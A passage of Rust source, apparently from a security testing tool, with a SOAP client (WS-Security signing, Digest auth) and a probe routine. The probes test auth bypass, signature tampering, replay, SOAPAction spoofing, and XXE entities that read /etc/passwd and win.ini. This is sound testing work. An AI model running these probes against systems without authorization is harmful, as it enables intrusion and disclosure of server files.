    pub action: String,
    pub xml: String,
    /// extra HTTP headers, "Name: value"
    pub headers: Vec<String>,
    pub auth: Auth,
    /// shown in History ("SOAP: <name>")
    pub name: String,
    /// add the exchange to History (default true)
    pub record: Option<bool>,
}

#[derive(Serialize)]
pub struct SoapResp {
    pub status: u16,
    pub ms: u64,
    pub size: usize,
    pub target: Target,
    pub request: MessageView,
    pub response: Option<MessageView>,
    pub fault: Option<String>,
    pub error: Option<String>,
    pub history_id: Option<u64>,
}

#[derive(Serialize)]
pub struct Built {
    pub target: Target,
    pub text: String,
}

fn rnd_hex(n: usize) -> String {
    use ring::rand::SecureRandom;
    let mut b = vec![0u8; n];
    let _ = ring::rand::SystemRandom::new().fill(&mut b);
    b.iter().map(|x| format!("{x:02X}")).collect()
}

fn iso(ts: i64) -> String {
    let days = ts.div_euclid(86_400);
    let s = ts.rem_euclid(86_400);
    // civil from days (Howard Hinnant)
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = yoe + era * 400 + if m <= 2 { 1 } else { 0 };
    format!("{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z", s / 3600, (s % 3600) / 60, s % 60)
}

/// The signing key + certificate of a client-certificate rule.
pub struct Signer {
    cert_der: Vec<u8>,
    key: SignKey,
}

enum SignKey {
    Rsa(ring::rsa::KeyPair),
    Ec(ring::signature::EcdsaKeyPair),
}

impl Signer {
    pub fn load(eng: &Engine, cert_id: &str) -> Result<Signer, String> {
        let rule = eng.settings().client_certs.into_iter().find(|c| c.id == cert_id || c.file == cert_id).ok_or("Choose a client certificate for signing (Settings → Client certificates, or Import in the Auth tab)")?;
        let path = crate::upstream::cert_dir(&eng.data_dir).join(&rule.file);
        let text = std::fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))?;
        Self::from_pem(&text)
    }

    pub fn from_pem(text: &str) -> Result<Signer, String> {
        let blocks = pem::parse_many(text.as_bytes()).map_err(|e| format!("not valid PEM: {e}"))?;
        let cert_der = blocks.iter().find(|b| b.tag() == "CERTIFICATE").map(|b| b.contents().to_vec()).ok_or("no certificate in the PEM")?;
        let rng = ring::rand::SystemRandom::new();
        let key = blocks
            .iter()
            .find_map(|b| match b.tag() {
                "PRIVATE KEY" => ring::rsa::KeyPair::from_pkcs8(b.contents())
                    .map(SignKey::Rsa)
                    .ok()
                    .or_else(|| ring::signature::EcdsaKeyPair::from_pkcs8(&ring::signature::ECDSA_P256_SHA256_FIXED_SIGNING, b.contents(), &rng).ok().map(SignKey::Ec)),
                "RSA PRIVATE KEY" => ring::rsa::KeyPair::from_der(b.contents()).ok().map(SignKey::Rsa),
                _ => None,
            })
            .ok_or("no usable private key (RSA, or EC P-256 in PKCS#8) next to the certificate")?;
        Ok(Signer { cert_der, key })
    }

    /// Signature algorithm (always SHA-256 based: ring can't create RSA-SHA1 signatures;
    /// the "sha1" option only switches the reference digests to SHA-1).
    fn method(&self, _sha1: bool) -> &'static str {
        match &self.key {
            SignKey::Ec(_) => "http://www.w3.org/2001/04/xmldsig-more#ecdsa-sha256",
            SignKey::Rsa(_) => "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256",
        }
    }

    fn sign(&self, data: &[u8], sha1: bool) -> Result<Vec<u8>, String> {
        let rng = ring::rand::SystemRandom::new();
        match &self.key {
            SignKey::Rsa(k) => {
                let mut sig = vec![0u8; k.public().modulus_len()];
                let _ = sha1;
                k.sign(&ring::signature::RSA_PKCS1_SHA256, &rng, data, &mut sig).map_err(|_| "RSA signing failed")?;
                Ok(sig)
            }
            SignKey::Ec(k) => Ok(k.sign(&rng, data).map_err(|_| "ECDSA signing failed")?.as_ref().to_vec()),
        }
    }
}

fn digest_b64(data: &[u8], sha1: bool) -> String {
    if sha1 {
        B64.encode(sha1::Sha1::digest(data))
    } else {
        B64.encode(sha2::Sha256::digest(data))
    }
}

/// Adds the WS-Security header (UsernameToken / Timestamp / X.509 signature) to an envelope.
pub fn apply_wssec(xml: &str, ws: &WsSec, signer: Option<&Signer>) -> Result<String, String> {
    let decl = if xml.trim_start().starts_with("<?xml") { xml.trim_start().split_once("?>").map(|(d, _)| format!("{d}?>\n")).unwrap_or_default() } else { String::new() };
    let mut root = xm::parse(xml).map_err(|e| format!("The request is not well-formed XML: {e}"))?;
    if root.local != "Envelope" {
        return Err("WS-Security needs a SOAP Envelope as the root element".into());
    }
    let env_ns = root.ns.clone();
    let ep = root.prefix.clone();
    let q = |l: &str| if ep.is_empty() { l.to_string() } else { format!("{ep}:{l}") };
    // Header (create before Body when missing), without any existing wsse:Security
    if !root.elements().any(|e| e.ns == env_ns && e.local == "Header") {
        let pos = root.children.iter().position(|c| matches!(c, Node::Element(e) if e.local == "Body")).unwrap_or(0);
        let h = Element::new(&q("Header"), root.scope.clone());
        root.children.insert(pos, Node::Element(h));
    }
    let sign = ws.sign && signer.is_some();
    let sha1 = ws.algorithm == "sha1";
    let body_id = format!("id-{}", rnd_hex(8));
    let ts_id = format!("TS-{}", rnd_hex(8));
    let ut_id = format!("UsernameToken-{}", rnd_hex(8));
    let bst_id = format!("X509-{}", rnd_hex(8));
    for c in root.children.iter_mut() {
        if let Node::Element(e) = c {
            if e.ns == env_ns && e.local == "Header" {
                e.children.retain(|n| !matches!(n, Node::Element(x) if x.ns == WSSE && x.local == "Security"));
                e.children.push(Node::Text("\u{0}WSSEC\u{0}".into()));
            }
            if sign && e.ns == env_ns && e.local == "Body" {
                e.attrs.retain(|a| !(a.local == "Id" && (a.prefix == "wsu" || a.ns == WSU)));
                if e.scope.get("wsu").map_or(true, |u| u != WSU) {
                    e.set_attr("xmlns:wsu", WSU);
                }
                e.set_attr("wsu:Id", &body_id);
            }
        }
    }
    // the Security header
    let now = crate::vault::now_secs() as i64 + ws.time_shift;
    let mut sec = format!("<wsse:Security xmlns:wsse=\"{WSSE}\" xmlns:wsu=\"{WSU}\"{}>", if ws.must_understand { format!(" {}=\"1\"", q("mustUnderstand")) } else { String::new() });
    if sign {
        sec.push_str(&format!("<wsse:BinarySecurityToken EncodingType=\"{B64_ENC}\" ValueType=\"{X509V3}\" wsu:Id=\"{bst_id}\">{}</wsse:BinarySecurityToken>", B64.encode(&signer.unwrap().cert_der)));
    }
    if ws.timestamp {
        let ttl = if ws.ttl == 0 { 300 } else { ws.ttl } as i64;
        sec.push_str(&format!("<wsu:Timestamp wsu:Id=\"{ts_id}\"><wsu:Created>{}</wsu:Created><wsu:Expires>{}</wsu:Expires></wsu:Timestamp>", iso(now), iso(now + ttl)));
    }
    if ws.username_token {
        let created = iso(now);
        let nonce = {
            use ring::rand::SecureRandom;
            let mut b = [0u8; 16];
            let _ = ring::rand::SystemRandom::new().fill(&mut b);
            b
        };
        let user = crate::vault::expand(&ws.username);
        let pw = crate::vault::expand(&ws.password);
        let digest_pw = ws.password_type != "text";
        let pw_value = if digest_pw {
            let mut h = sha1::Sha1::new();
            h.update(nonce);
            h.update(created.as_bytes());
            h.update(pw.as_bytes());
            B64.encode(h.finalize())
        } else {
            pw
        };
        sec.push_str(&format!("<wsse:UsernameToken wsu:Id=\"{ut_id}\"><wsse:Username>{}</wsse:Username><wsse:Password Type=\"{}\">{}</wsse:Password>", xm::esc_text(&user), if digest_pw { PW_DIGEST } else { PW_TEXT }, xm::esc_text(&pw_value)));
        if ws.nonce || digest_pw {
            sec.push_str(&format!("<wsse:Nonce EncodingType=\"{B64_ENC}\">{}</wsse:Nonce>", B64.encode(nonce)));
        }
        if ws.created || digest_pw {
            sec.push_str(&format!("<wsu:Created>{created}</wsu:Created>"));
        }
        sec.push_str("</wsse:UsernameToken>");
    }
    sec.push_str("</wsse:Security>");
    let staged = xm::to_string(&root).replace("\u{0}WSSEC\u{0}", &sec);
    if !sign {
        return Ok(format!("{decl}{staged}"));
    }
    // sign: digests over the canonical forms of the referenced parts
    let doc = xm::parse(&staged)?;
    let by_id = |id: &str| doc.find(&|e: &Element| e.attr_ns(WSU, "Id") == Some(id)).map(xm::exc_c14n);
    let mut refs = vec![body_id.clone()];
    if ws.timestamp && ws.sign_timestamp {
        refs.push(ts_id.clone());
    }
    if ws.username_token && ws.sign_username_token {
        refs.push(ut_id.clone());
    }
    let s = signer.unwrap();
    let digest_alg = if sha1 { "http://www.w3.org/2000/09/xmldsig#sha1" } else { "http://www.w3.org/2001/04/xmlenc#sha256" };
    let mut si = format!("<ds:SignedInfo><ds:CanonicalizationMethod Algorithm=\"{EXC_C14N}\"/><ds:SignatureMethod Algorithm=\"{}\"/>", s.method(sha1));
    for id in &refs {
        let c = by_id(id).ok_or_else(|| format!("internal: #{id} not found"))?;
        si.push_str(&format!(
            "<ds:Reference URI=\"#{id}\"><ds:Transforms><ds:Transform Algorithm=\"{EXC_C14N}\"/></ds:Transforms><ds:DigestMethod Algorithm=\"{digest_alg}\"/><ds:DigestValue>{}</ds:DigestValue></ds:Reference>",
            digest_b64(c.as_bytes(), sha1)
        ));
    }
    si.push_str("</ds:SignedInfo>");
    // canonical SignedInfo as it will appear inside <ds:Signature xmlns:ds=…>
    let si_doc = xm::parse(&format!("<ds:Signature xmlns:ds=\"{DS}\">{si}</ds:Signature>"))?;
    let si_c14n = xm::exc_c14n(si_doc.child(DS, "SignedInfo").ok_or("internal: SignedInfo")?);
    let sig = s.sign(si_c14n.as_bytes(), sha1)?;
    let signature = format!(
        "<ds:Signature xmlns:ds=\"{DS}\" Id=\"SIG-{}\">{si}<ds:SignatureValue>{}</ds:SignatureValue><ds:KeyInfo><wsse:SecurityTokenReference><wsse:Reference URI=\"#{bst_id}\" ValueType=\"{X509V3}\"/></wsse:SecurityTokenReference></ds:KeyInfo></ds:Signature>",
        rnd_hex(6),
        B64.encode(sig)
    );
    let final_xml = xm::to_string(&doc).replacen("</wsse:Security>", &format!("{signature}</wsse:Security>"), 1);
    Ok(format!("{decl}{final_xml}"))
}

fn content_headers(version: &str, action: &str) -> Vec<String> {
    if version == "1.2" {
        let a = if action.is_empty() { String::new() } else { format!(";action=\"{action}\"") };
        vec![format!("Content-Type: application/soap+xml;charset=UTF-8{a}")]
    } else {
        vec!["Content-Type: text/xml;charset=UTF-8".into(), format!("SOAPAction: \"{action}\"")]
    }
}

/// Builds the exact HTTP request (vault placeholders, Hackvertor tags, WS-Security, auth).
pub fn build_request(eng: &Engine, r: &SoapReq) -> Result<(Target, String), String> {
    let (target, path) = http::parse_absolute(r.endpoint.trim()).ok_or("Set a valid endpoint URL (http:// or https://)")?;
    let mut xml = crate::hackvertor::apply(&r.xml);
    if r.auth.ws_on() {
        let signer = if r.auth.ws.sign { Some(Signer::load(eng, &r.auth.ws.cert_id)?) } else { None };
        xml = apply_wssec(&xml, &r.auth.ws, signer.as_ref())?;
    }
    let authority = target.origin().split("://").nth(1).unwrap_or("").to_string();
    let mut lines = vec![format!("POST {path} HTTP/1.1"), format!("Host: {authority}")];
    lines.extend(content_headers(&r.version, &r.action));
    match r.auth.kind.as_str() {
        "basic" => {
            let up = format!("{}:{}", crate::vault::expand(&r.auth.username), crate::vault::expand(&r.auth.password));
            lines.push(format!("Authorization: Basic {}", B64.encode(up)));
        }
        "bearer" => lines.push(format!("Authorization: Bearer {}", crate::vault::expand(r.auth.token.trim()))),
        _ => {}
    }
    lines.push("User-Agent: Belchy SOAP".into());
    for h in r.headers.iter().filter(|h| h.contains(':')) {
        let h = crate::vault::expand(h.trim());
        let name = h.split(':').next().unwrap_or("").trim().to_ascii_lowercase();
        lines.retain(|l| l.split(':').next().map_or(true, |n| n.trim().to_ascii_lowercase() != name) || l.starts_with("POST "));
        lines.push(h);
    }
    Ok((target, format!("{}\r\n\r\n{}", lines.join("\r\n"), xml)))
}

fn md5_hex(s: &str) -> String {
    md5::Md5::digest(s.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
}

fn sha256_hex(s: &str) -> String {
    sha2::Sha256::digest(s.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
}

/// `Authorization: Digest …` for a `WWW-Authenticate: Digest …` challenge (RFC 7616).
pub fn digest_auth(challenge: &str, user: &str, pass: &str, method: &str, uri: &str, cnonce: &str) -> Option<String> {
    let c = challenge.trim();
    let params = c.strip_prefix("Digest").or_else(|| c.strip_prefix("digest"))?;
    let mut m: HashMap<String, String> = HashMap::new();
    let re = regex::Regex::new(r#"(\w+)=(?:"([^"]*)"|([^,\s]+))"#).ok()?;
    for cap in re.captures_iter(params) {
        m.insert(cap[1].to_ascii_lowercase(), cap.get(2).or_else(|| cap.get(3)).map(|x| x.as_str().to_string()).unwrap_or_default());
    }
    let realm = m.get("realm").cloned().unwrap_or_default();
    let nonce = m.get("nonce")?.clone();
    let algo = m.get("algorithm").cloned().unwrap_or_else(|| "MD5".into());
    let h = |s: &str| if algo.to_ascii_uppercase().starts_with("SHA-256") { sha256_hex(s) } else { md5_hex(s) };
    let mut ha1 = h(&format!("{user}:{realm}:{pass}"));
    if algo.to_ascii_lowercase().ends_with("-sess") {
        ha1 = h(&format!("{ha1}:{nonce}:{cnonce}"));
    }
    let ha2 = h(&format!("{method}:{uri}"));
    let qop = m.get("qop").map(|q| if q.split(',').any(|x| x.trim() == "auth") { "auth".to_string() } else { q.split(',').next().unwrap_or("").trim().to_string() });
    let nc = "00000001";
    let response = match &qop {
        Some(q) if !q.is_empty() => h(&format!("{ha1}:{nonce}:{nc}:{cnonce}:{q}:{ha2}")),
        _ => h(&format!("{ha1}:{nonce}:{ha2}")),
    };
    let mut out = format!("Digest username=\"{user}\", realm=\"{realm}\", nonce=\"{nonce}\", uri=\"{uri}\", algorithm={algo}, response=\"{response}\"");
    if let Some(q) = qop.filter(|q| !q.is_empty()) {
        out.push_str(&format!(", qop={q}, nc={nc}, cnonce=\"{cnonce}\""));
    }
    if let Some(o) = m.get("opaque") {
        out.push_str(&format!(", opaque=\"{o}\""));
    }
    Some(out)
}

/// faultstring / Reason text of a SOAP Fault in `body`, if any.
pub fn fault_of(body: &str) -> Option<String> {
    let root = xm::parse(body).ok()?;
    let f = root.find(&|e: &Element| e.local == "Fault" && (e.ns == ENV11 || e.ns == ENV12))?;
    let text = f
        .child_local("faultstring")
        .map(|x| x.text())
        .or_else(|| f.child_local("Reason").map(|r| r.text()))
        .unwrap_or_else(|| f.text());
    Some(text.trim().chars().take(500).collect())
}

fn response_body(resp: &[u8]) -> String {
    let bs = http::split_head(resp);
    let head = Head::parse(&resp[..bs]);
    let (b, _) = http::decode_body(&head, &resp[bs..]);
    String::from_utf8_lossy(&b).into_owned()
}

/// Sends a prepared request text; follows a Digest challenge once. Records it in History.
async fn send_text(eng: &Arc<Engine>, target: &Target, text: &str, r: &SoapReq, label: &str) -> SoapResp {
    let mut raw = http::text_to_message(text, true, true);
    let timeout = eng.timeout();
    let started = Instant::now();
    crate::throttle::wait(&target.host).await;
    let mut res = crate::client::send(target, &raw, timeout).await;
    if r.auth.kind == "digest" {
        if let Ok(ex) = &res {
            if ex.status == 401 {
                let head = Head::parse(&ex.response[..http::split_head(&ex.response)]);
                if let Some(ch) = head.headers.iter().filter(|(k, _)| k.eq_ignore_ascii_case("www-authenticate")).map(|(_, v)| v.clone()).find(|v| v.trim_start().to_ascii_lowercase().starts_with("digest")) {
                    let (_, path, q) = http::request_line_parts(&raw);
                    let uri = if q.is_empty() { path } else { format!("{path}?{q}") };
                    if let Some(h) = digest_auth(&ch, &crate::vault::expand(&r.auth.username), &crate::vault::expand(&r.auth.password), "POST", &uri, &rnd_hex(8).to_ascii_lowercase()) {
                        let t2 = {
                            let (head, body) = text.split_once("\r\n\r\n").unwrap_or((text, ""));
                            format!("{head}\r\nAuthorization: {h}\r\n\r\n{body}")
                        };
                        raw = http::text_to_message(&t2, true, true);
                        res = crate::client::send(target, &raw, timeout).await;
                    }
                }
            }
        }
    }
    let ms = started.elapsed().as_millis() as u64;
    let record = r.record.unwrap_or(true);
    let entry = record.then(|| {
        let e = eng.add_entry(target.clone(), raw.clone());
        let comment = format!("{label}{}", if r.name.is_empty() { String::new() } else { format!(": {}", r.name) });
        eng.update_ref(e, move |x| {
            x.highlight = Some("cyan".into());
            x.comment = comment;
        });
        e
    });
    match res {
        Ok(ex) => {
            let status = ex.status;
            let body = response_body(&ex.response);
            let fault = fault_of(&body);
            let size = body.len();
            let view = http::view(&ex.response);
            if let Some(e) = entry {
                let response = ex.response;
                eng.update_ref(e, move |x| {
                    x.response = Some(response);
                    x.status = Some(status);
                    x.duration_ms = Some(ms);
                    x.state = EntryState::Done;
                });
            }
            SoapResp { status, ms, size, target: target.clone(), request: http::view(&raw), response: Some(view), fault, error: None, history_id: entry.map(|e| e.id) }
        }
        Err(e) => {
            let msg = format!("{e:#}");
            if let Some(en) = entry {
                let m2 = msg.clone();
                eng.update_ref(en, move |x| {
                    x.state = EntryState::Error;
                    x.error = Some(m2);
                });
            }
            SoapResp { status: 0, ms, size: 0, target: target.clone(), request: http::view(&raw), response: None, fault: None, error: Some(msg), history_id: entry.map(|e| e.id) }
        }
    }
}

pub async fn send(eng: &Arc<Engine>, r: &SoapReq) -> Result<SoapResp, String> {
    let (target, text) = build_request(eng, r)?;
    Ok(send_text(eng, &target, &text, r, "SOAP").await)
}

// =========================================================================== security probes

#[derive(Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct AttackOpts {
    /// other operations of the interface: (name, soapAction)
    pub others: Vec<(String, String)>,
    /// include the (small) entity-expansion bomb
    pub dos: bool,
}

#[derive(Serialize, Clone, Debug)]
pub struct Probe {
    pub name: String,
    pub detail: String,
    /// vulnerable | suspicious | ok | info | error | skipped
    pub verdict: String,
    pub status: u16,
    pub ms: u64,
    pub size: usize,
    pub fault: Option<String>,
    pub history_id: Option<u64>,
}

fn accepted(r: &SoapResp) -> bool {
    (200..300).contains(&r.status) && r.fault.is_none()
}

fn first_body_child(r: &SoapResp) -> Option<String> {
    let raw = r.response.as_ref()?.raw.clone();
    let body = raw.split_once("\r\n\r\n").or_else(|| raw.split_once("\n\n")).map(|x| x.1).unwrap_or("");
    let root = xm::parse(body).ok()?;
    let b = root.child_local("Body")?;
    let x = b.elements().next().map(|e| e.local.clone());
    x
}

fn body_text(r: &SoapResp) -> String {
    r.response.as_ref().map(|v| v.pretty.clone()).unwrap_or_default()
}

const STACK_RE: &str = r"(?i)(\bat [a-z0-9_$.]+\([A-Za-z0-9_]+\.java:\d+\)|java\.lang\.[A-Za-z]+Exception|System\.[A-Za-z.]+Exception|\bat [A-Za-z0-9_.]+ in [A-Za-z]:\\|Traceback \(most recent call last\)|org\.apache\.(axis|cxf)|com\.sun\.xml\.ws|stack ?trace)";

/// Sets the first leaf value inside the Body to `marker` (returns None when there is none).
fn with_first_leaf(xml: &str, marker: &str) -> Option<String> {
    let mut root = xm::parse(xml).ok()?;
    let body = root.find_mut(&|e: &Element| e.local == "Body")?;
    fn first_leaf(e: &mut Element) -> Option<&mut Element> {
        if e.elements().next().is_none() {
            return Some(e);
        }
        for c in e.elements_mut() {
            if let Some(x) = first_leaf(c) {
                return Some(x);
            }
        }
        None
    }
    let mut target = None;
    for c in body.elements_mut() {
        target = first_leaf(c);
        if target.is_some() {
            break;
        }
    }
    let leaf = target?;
    leaf.children = vec![Node::Text(marker.into())];
    let decl = if xml.trim_start().starts_with("<?xml") { xml.trim_start().split_once("?>").map(|(d, _)| format!("{d}?>\n")).unwrap_or_default() } else { String::new() };
    Some(format!("{decl}{}", xm::to_string(&root)))
}

fn with_doctype(xml: &str, subset: &str, entity_ref: &str) -> Option<String> {
    let marked = with_first_leaf(xml, "\u{1}ENT\u{1}")?;
    let root_name = xm::parse(xml).ok()?.name;
    let (decl, rest) = match marked.split_once("?>") {
        Some((d, r)) if marked.trim_start().starts_with("<?xml") => (format!("{d}?>"), r.to_string()),
        _ => (String::new(), marked.clone()),
    };
    Some(format!("{decl}<!DOCTYPE {root_name} [{subset}]>{}", rest.replace("\u{1}ENT\u{1}", entity_ref)))
}

/// Sends `base` with a DOCTYPE + entity reference injected into the final message — after auth /
/// WS-Security were applied (WS-Security would otherwise re-serialize the XML and drop the DTD).
/// The XML signature is left out: the body changes anyway.
async fn send_doctype(eng: &Arc<Engine>, base: &SoapReq, subset: &str, entity: &str, label: &str) -> Result<Option<SoapResp>, String> {
    let mut b = base.clone();
    b.auth.ws.sign = false;
    let (target, text) = build_request(eng, &b)?;
    let (head, body) = text.split_once("\r\n\r\n").unwrap_or((text.as_str(), ""));
    let Some(x) = with_doctype(body, subset, entity) else { return Ok(None) };
    let full = format!("{head}\r\n\r\n{x}");
    b.name = format!("{} ({label})", base.name);
    Ok(Some(send_text(eng, &target, &full, &b, "SOAP attack").await))
}

/// Runs the probes one after the other. Stopped from the Jobs list, it returns what it has.
pub async fn attack(eng: &Arc<Engine>, base: &SoapReq, opts: &AttackOpts) -> Result<Vec<Probe>, String> {
    let id = crate::engine::now_ms();
    let job = crate::jobs::begin(crate::jobs::Start { kind: "soap", id: id.to_string(), title: "SOAP security probes".into(), target: base.endpoint.trim().to_string(), view: "soap", unit: "probes", ..Default::default() });
    let mut probes = Vec::new();
    let res = attack_inner(eng, base, opts, id, &job.handle(), &mut probes).await;
    crate::runctl::finish(id);
    let stopped = matches!(&res, Err(e) if e == STOPPED);
    job.end(stopped, res.as_ref().err().filter(|_| !stopped).cloned());
    match res {
        Err(e) if !stopped => Err(e),
        _ => Ok(probes),
    }
}

const STOPPED: &str = "Stopped";

async fn attack_inner(eng: &Arc<Engine>, base: &SoapReq, opts: &AttackOpts, id: u64, job: &crate::jobs::Handle, probes: &mut Vec<Probe>) -> Result<(), String> {
    // before every probe: wait while paused, leave when stopped
    let hold = || async move {
        job.gate(|| crate::runctl::cancelled(id)).await;
        if crate::runctl::cancelled(id) { Err(STOPPED.to_string()) } else { Ok(()) }
    };
    let stack = regex::Regex::new(STACK_RE).unwrap();
    let mut push = |p: Probe, r: Option<&SoapResp>| {
        let _ = r;
        job.label(&p.name);
        probes.push(p);
        job.progress(probes.len(), 0);
        job.found(probes.iter().filter(|p| p.verdict == "vulnerable").count());
    };
    let mk = |name: &str, detail: String, verdict: &str, r: &SoapResp| Probe { name: name.into(), detail, verdict: verdict.into(), status: r.status, ms: r.ms, size: r.size, fault: r.fault.clone().or_else(|| r.error.clone()), history_id: r.history_id };
    let run = |r: SoapReq| async move {
        hold().await?;
        send(eng, &r).await
    };
    let mut req = base.clone();
    req.name = format!("{} (baseline)", base.name);
    let baseline = run(req).await?;
    let base_ok = accepted(&baseline);
    push(mk("Baseline", if base_ok { "The request as configured is accepted.".into() } else { "The request as configured is rejected: some probes below can't conclude.".into() }, "info", &baseline), Some(&baseline));
    let report = |name: &str, sev: crate::checks::Severity, detail: &str, r: &SoapResp| {
        if let Some(id) = r.history_id {
            if let Some((t, rq, rs)) = eng.with_entry(id, |e| (e.target.clone(), e.request.clone(), e.response.clone())) {
                eng.checks.add_rich(
                    &eng.app,
                    crate::checks::RichIssue {
                        check_id: format!("soap:{}", name.to_ascii_lowercase().replace(' ', "-")),
                        name: format!("SOAP: {name}"),
                        severity: sev,
                        confidence: crate::checks::Confidence::Firm,
                        source: "SOAP".into(),
                        detail: detail.to_string(),
                        description: String::new(),
                        remediation: String::new(),
                        param: None,
                        payload: None,
                        dedupe: format!("soap|{name}|{}", base.endpoint),
                    },
                    t,
                    rq,
                    rs,
                );
            }
        }
    };
    use crate::checks::Severity as S;

    // ---- authentication
    if base.auth.any() {
        let mut r = base.clone();
        r.auth = Auth { kind: "none".into(), ..Default::default() };
        r.name = format!("{} (no auth)", base.name);
        let x = run(r).await?;
        if base_ok && accepted(&x) {
            let d = "The operation answered normally with every credential removed (HTTP auth and WS-Security).";
            report("Authentication not enforced", S::High, d, &x);
            push(mk("No authentication", d.into(), "vulnerable", &x), None);
        } else {
            push(mk("No authentication", "Rejected without credentials.".into(), "ok", &x), None);
        }
    }
    if base.auth.ws.sign {
        let mut r = base.clone();
        r.auth.ws.sign = false;
        r.name = format!("{} (signature removed)", base.name);
        let x = run(r).await?;
        if base_ok && accepted(&x) {
            let d = "The service accepts the message without an XML signature: signing is not required.";
            report("WS-Security signature not required", S::High, d, &x);
            push(mk("Signature removed", d.into(), "vulnerable", &x), None);
        } else {
            push(mk("Signature removed", "Unsigned message rejected.".into(), "ok", &x), None);
        }
        // tamper after signing
        let (target, text) = build_request(eng, base)?;
        let (head, body) = text.split_once("\r\n\r\n").unwrap_or((&text, ""));
        match with_first_leaf(body, "BELCHY-TAMPERED") {
            Some(t) => {
                let mut r = base.clone();
                r.name = format!("{} (signed body tampered)", base.name);
                hold().await?;
                let x = send_text(eng, &target, &format!("{head}\r\n\r\n{t}"), &r, "SOAP attack").await;
                if base_ok && accepted(&x) {
                    let d = "A value inside the signed Body was changed after signing and the service still accepted it: the XML signature is not verified (or not over the Body).";
                    report("WS-Security signature not verified", S::Critical, d, &x);
                    push(mk("Signed body tampered", d.into(), "vulnerable", &x), None);
                } else {
                    push(mk("Signed body tampered", "Tampered message rejected.".into(), "ok", &x), None);
                }
            }
            None => {}
        }
    }
    if base.auth.ws.timestamp {
        let mut r = base.clone();
        r.auth.ws.time_shift = -2 * 86_400;
        r.name = format!("{} (expired timestamp)", base.name);
        let x = run(r).await?;
        if base_ok && accepted(&x) {
            let d = "A message whose wsu:Timestamp expired a day ago was accepted: captured messages can be replayed.";
            report("Expired WS-Security timestamp accepted", S::Medium, d, &x);
            push(mk("Expired timestamp", d.into(), "vulnerable", &x), None);
        } else {
            push(mk("Expired timestamp", "Expired message rejected.".into(), "ok", &x), None);
        }
    }
    if base.auth.ws.username_token {
        let mut r = base.clone();
        r.auth.ws.password = format!("{}-wrong", crate::vault::expand(&base.auth.ws.password));
        r.name = format!("{} (wrong password)", base.name);
        let x = run(r).await?;
        if base_ok && accepted(&x) {
            let d = "The UsernameToken password is not checked: a wrong password was accepted.";
            report("UsernameToken password not checked", S::High, d, &x);
            push(mk("Wrong password", d.into(), "vulnerable", &x), None);
        } else {
            push(mk("Wrong password", "Wrong password rejected.".into(), "ok", &x), None);
        }
        // replay the exact same message (same nonce / created)
        let (target, text) = build_request(eng, base)?;
        let mut r = base.clone();
        r.name = format!("{} (replay 1)", base.name);
        hold().await?;
        let _first = send_text(eng, &target, &text, &r, "SOAP attack").await;
        r.name = format!("{} (replay 2)", base.name);
        let x = send_text(eng, &target, &text, &r, "SOAP attack").await;
        if base_ok && accepted(&x) {
            let d = "Sending the identical message (same nonce and Created) twice was accepted both times: nonces are not cached, so captured messages can be replayed.";
            report("WS-Security nonce replay accepted", S::Medium, d, &x);
            push(mk("Replayed message", d.into(), "vulnerable", &x), None);
        } else {
            push(mk("Replayed message", "Replay rejected.".into(), "ok", &x), None);
        }
    }

    // ---- SOAPAction spoofing / dispatch
    if base.version != "1.2" || !base.action.is_empty() {
        let mut r = base.clone();
        r.action = String::new();
        r.name = format!("{} (empty SOAPAction)", base.name);
        let x = run(r).await?;
        push(mk("Empty SOAPAction", if accepted(&x) { "Accepted without a SOAPAction: the service dispatches on the body.".into() } else { "Rejected without a SOAPAction.".into() }, "info", &x), None);
        let own = first_body_child(&baseline);
        for (op, action) in opts.others.iter().filter(|(_, a)| !a.is_empty() && *a != base.action).take(6) {
            let mut r = base.clone();
            r.action = action.clone();
            r.name = format!("{} (SOAPAction of {op})", base.name);
            let x = run(r).await?;
            let resp_el = first_body_child(&x);
            if accepted(&x) && resp_el.as_deref().map_or(false, |e| e.eq_ignore_ascii_case(&format!("{op}Response"))) && own != resp_el {
                let d = format!("With the body of {} but the SOAPAction of {op}, the service executed {op}: it dispatches on SOAPAction. If a gateway / WAF authorizes on the body element, privileged operations can be smuggled.", base.name);
                report("SOAPAction spoofing", S::Medium, &d, &x);
                push(mk(&format!("SOAPAction of {op}"), d, "vulnerable", &x), None);
            } else {
                push(mk(&format!("SOAPAction of {op}"), if accepted(&x) { "Accepted, but the body decided which operation ran.".into() } else { "Rejected (SOAPAction must match the body).".into() }, if accepted(&x) { "info" } else { "ok" }, &x), None);
            }
        }
    }

    // ---- XXE (the DOCTYPE is injected into the final message, after auth / WS-Security)
    hold().await?;
    if let Some(resp) = send_doctype(eng, base, "<!ENTITY bx \"BELCHYXXE7331\">", "&bx;", "XXE: internal entity").await? {
        let t = body_text(&resp);
        if t.contains("BELCHYXXE7331") {
            let d = "A DOCTYPE with an internal entity was accepted and the entity was expanded into the response: the parser processes DTDs (XXE likely).";
            report("XML entities processed (XXE)", S::Medium, d, &resp);
            push(mk("XXE: internal entity", d.into(), "vulnerable", &resp), None);
        } else if accepted(&resp) {
            push(mk("XXE: internal entity", "DOCTYPE accepted, but the entity value is not reflected: check the external probes / OOB.".into(), "suspicious", &resp), None);
        } else {
            push(mk("XXE: internal entity", "DOCTYPE rejected.".into(), "ok", &resp), None);
        }
    }
    for (label, uri, marker) in [("XXE: /etc/passwd", "file:///etc/passwd", "root:x:0:0"), ("XXE: win.ini", "file:///c:/windows/win.ini", "[fonts]")] {
        hold().await?;
        if let Some(resp) = send_doctype(eng, base, &format!("<!ENTITY bx SYSTEM \"{uri}\">"), "&bx;", label).await? {
            if body_text(&resp).to_ascii_lowercase().contains(&marker.to_ascii_lowercase()) {
                let d = format!("An external entity pointing at {uri} was resolved and the file contents came back in the response.");
                report("XXE: local file disclosure", S::High, &d, &resp);
                push(mk(label, d, "vulnerable", &resp), None);
            } else {
                push(mk(label, "No file contents in the response.".into(), "ok", &resp), None);
            }
        }
    }
    if eng.oob.config().enabled {
